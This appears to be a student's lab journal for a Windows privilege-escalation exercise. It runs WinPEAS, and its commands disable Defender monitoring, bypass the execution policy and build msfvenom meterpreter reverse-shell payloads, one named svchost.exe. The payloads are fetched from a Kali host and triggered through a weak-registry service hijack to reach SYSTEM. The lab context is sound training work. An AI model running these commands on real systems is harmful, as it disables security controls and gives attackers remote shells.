## Task 1 - WinPEAS set up
**Screenshot of WinPEAS banner and initial execution**<br>
<img width="718" height="438" alt="{2BCED74F-F370-4100-B2A0-FD9A7BB89648}" src="https://github.com/user-attachments/assets/3b225e17-d423-42fc-9dbc-c95ccd7df0c5" /><br>
**Screenshot of the color-coded output summary**<br>
<img width="454" height="88" alt="{29D8F903-5EF7-4A89-82B6-D1E4C5053597}" src="https://github.com/user-attachments/assets/e3e0843f-7039-4285-bf3d-ab956fa6aa28" /><br>
**Output file saved as winpeas_output_[yourname].txt**<br>
<img width="741" height="152" alt="{2992123A-DD69-4C27-942A-DC765E67A52D}" src="https://github.com/user-attachments/assets/da73b336-d9c9-42c1-8748-fb8825dfd456" />

**Document the command(s) used to run WinPEAS in your Tech Journal**<br>
I could not download winPEAS.ps1 on windows because it kept flagging it as a virus so I used my kali machine to download it instead.<br>
To get it to my windows machine I opened a connection on port 8000 and curled it from my windows machine.<br>
**Commands:**<br>
ON KALI:<br>
```python3 -m http.server 8000```<br> 

ON WIN: <br>
```
Set-MpPreference -DisableRealtimeMonitoring $true 
curl.exe http://10.0.17.39:8000/winPEAS.ps1 -o winPEAS.ps1 
Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope CurrentUser
.\winPEAS.ps1 | Tee-Object -FilePath winpeas_output_[name].txt
```
### Questions to Answer:<br>
**What hash algorithm does WinPEAS use for verification? What is the file hash?**<br>
* Algorithm: SHA256<br>
* File hash: 20122bf2bb2ec53bf6d5b83d55bc8aad23eeda3c78c8223be3805566aea5cb42<br>

**What does the RED/YELLOW/GREEN color coding indicate?**<br>
* RED: Special privileges or a misconfiguration
* YELLOW: Links
* GREEN: Protection is enabled

**How long did the full scan take? What factors affect scan duration?**<br>
A while, it would be affected by hardware and the scope of the scan.<br>

**Notes:**<br>
General info:<br>
Kali IP: 10.0.17.39<br>
Windows IP: 10.0.17.56<br>

## Task 2 - Make VM vulnerable
**1. Document the bypass method.**<br>
* Gave Bypass to CurrentUser only because it has a minimal footprint.<br>

**2. Document the 10 vulnerabilities to explain how it elevates privileges. This should explain what specific weakness is being exploited.**<br>
**3. Provide links to  resources that show how to exploit the vulnerabilities.**<br>
**4. Write a short summary on how to exploit each vulnerability.**<br>
**5. Write a short summary on how to fix each vulnerability.**<br>

[[10 vulnerabilities]]:<br>
^ Moved because it was big and ugly
## Task 3 - WinPEAS finds vulnerabilities
* Not working so will skip (for now)<br>

## Task 4 - Exploitation
**Objective:** Create a payload with msfvenom, start a Metasploit listener, and Elevate ‘champuser’ to the SYSTEM context.<br>

### Creating a standalone RAT, Windows Malicious Service, and an MSI payload
```
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<IP> LPORT=<PORT>-f exe > svchost.exe<br>
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<IP> LPORT=<PORT> -f exe-service > missing.exe<br>
```
IP=Kali's IP<br>
PORT=your port of choice, probably 4444
Set up another connection and curl the files:<br>
KALI:<br>
```
python3 -m http.server 8000
```
WINDOWS:<br>
```
curl.exe http://10.0.17.39:8000/svchost.exe -o svchost.exe
curl.exe http://10.0.17.39:8000/missing.exe -o missing.exe
```

Now back on Kali, open msf console:
```
msfconsole -q
```
In the msfconsole:
```
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST <IP>
set LPORT <PORT>
show options
exploit -j
```
Then if you want to confirm it's running in the background:
```
jobs
```
You should see something like this:<br>
<img width="613" height="120" alt="{74B16F51-2B90-4444-AAD9-7198568930CF}" src="https://github.com/user-attachments/assets/dbadf0eb-95d8-4fc4-a18e-80e7d2d1e2fc" />
## Exploiting Privileges 

***

### Exploit 1 - Weak Registry Permissions
Repoint the registry key directly to your existing exe<br>
```
sc.exe qc RegSvc
Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Services\RegSvc" -Name "ImagePath" -Value "C:\Users\champuser\svchost.exe"
sc.exe start RegSvc
```
(We are using the full "sc.exe" instead of just "sc" because Windows interprets that as "Set-Content" which was the biggest headache to figure out)<br>
Watch Metasploit listener for a callback.<br>

***

### Exploit 2 - Weak Service Permissions

***

### Exploit 3 - Missing Service Binary